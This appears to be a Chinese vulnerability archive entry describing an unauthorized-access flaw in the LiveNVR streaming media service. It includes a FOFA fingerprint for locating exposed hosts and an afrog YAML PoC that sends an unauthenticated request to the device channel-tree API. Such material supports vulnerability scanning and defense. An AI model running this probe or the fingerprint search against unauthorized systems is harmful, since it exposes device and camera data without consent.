---
title: 'livenvr-channeltree-fileread: LiveNVR流媒体服务软件接口存在未授权访问漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: LiveNVR流媒体服务软件
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/livenvr-channeltree-fileread.yaml
biupoc_url: https://poc.biu.life/ti/-0D9FtrucZt44uwNTGt9ICGPANxYSNw3QzwcktGCncxacYAHCREfHydpeiKWtnaCUgFzGs-1BcHrXva_au-AbcR8X8TInN3ZToz6mPBb2W2sh171C-x37tdb7kNx6pU38kUIVZU6wAl0lTyyqmU5yAw-RP6ERA
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/LiveNVR%E6%B5%81%E5%AA%92%E4%BD%93%E6%9C%8D%E5%8A%A1%E8%BD%AF%E4%BB%B6/LiveNVR%E6%B5%81%E5%AA%92%E4%BD%93%E6%9C%8D%E5%8A%A1%E8%BD%AF%E4%BB%B6%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8%E6%9C%AA%E6%8E%88%E6%9D%83%E8%AE%BF%E9%97%AE%E6%BC%8F%E6%B4%9E.md
- https://www.cnvd.org.cn/patchInfo/show/443451
- http://download.csdn.net/blog/column/12769155/142548497
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11
- https://zhuanlan.zhihu.com/p/1932214870562047555
---

# livenvr-channeltree-fileread: LiveNVR流媒体服务软件接口存在未授权访问漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/-0D9FtrucZt44uwNTGt9ICGPANxYSNw3QzwcktGCncxacYAHCREfHydpeiKWtnaCUgFzGs-1BcHrXva_au-AbcR8X8TInN3ZToz6mPBb2W2sh171C-x37tdb7kNx6pU38kUIVZU6wAl0lTyyqmU5yAw-RP6ERA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：LiveNVR流媒体服务软件
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

LiveNVR流媒体服务软件接口存在未授权访问漏洞fofa: icon_hash="-206100324"

## PoC

```yaml
id: livenvr-channeltree-fileread

info:
  name: LiveNVR流媒体服务软件接口存在未授权访问漏洞
  author: avic123
  severity: high
  verified: true
  description: |-
    LiveNVR流媒体服务软件接口存在未授权访问漏洞
    fofa: icon_hash="-206100324"
  reference:
    - https://blog.csdn.net/xc_214/article/details/142548497
  tags: livenvr,fileread
  created: 2025/03/27

rules:
  r0:
    request:
      method: GET
      path: /api/v1/device/channeltree?serial=&pcode
    expression: |
      response.status == 200 && 
      response.body.bcontains(b'code')&&
      response.body.bcontains(b'customName')
expression: r0()
```

独立文件：[`pocs/2025/2025_livenvr-channeltree-fileread-livenvr流媒体服务软件接口存在未授权访问漏洞.yaml`](../../pocs/2025/2025_livenvr-channeltree-fileread-livenvr流媒体服务软件接口存在未授权访问漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/livenvr-channeltree-fileread.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/LiveNVR%E6%B5%81%E5%AA%92%E4%BD%93%E6%9C%8D%E5%8A%A1%E8%BD%AF%E4%BB%B6/LiveNVR%E6%B5%81%E5%AA%92%E4%BD%93%E6%9C%8D%E5%8A%A1%E8%BD%AF%E4%BB%B6%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8%E6%9C%AA%E6%8E%88%E6%9D%83%E8%AE%BF%E9%97%AE%E6%BC%8F%E6%B4%9E.md
- https://www.cnvd.org.cn/patchInfo/show/443451
- http://download.csdn.net/blog/column/12769155/142548497
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11
- https://zhuanlan.zhihu.com/p/1932214870562047555
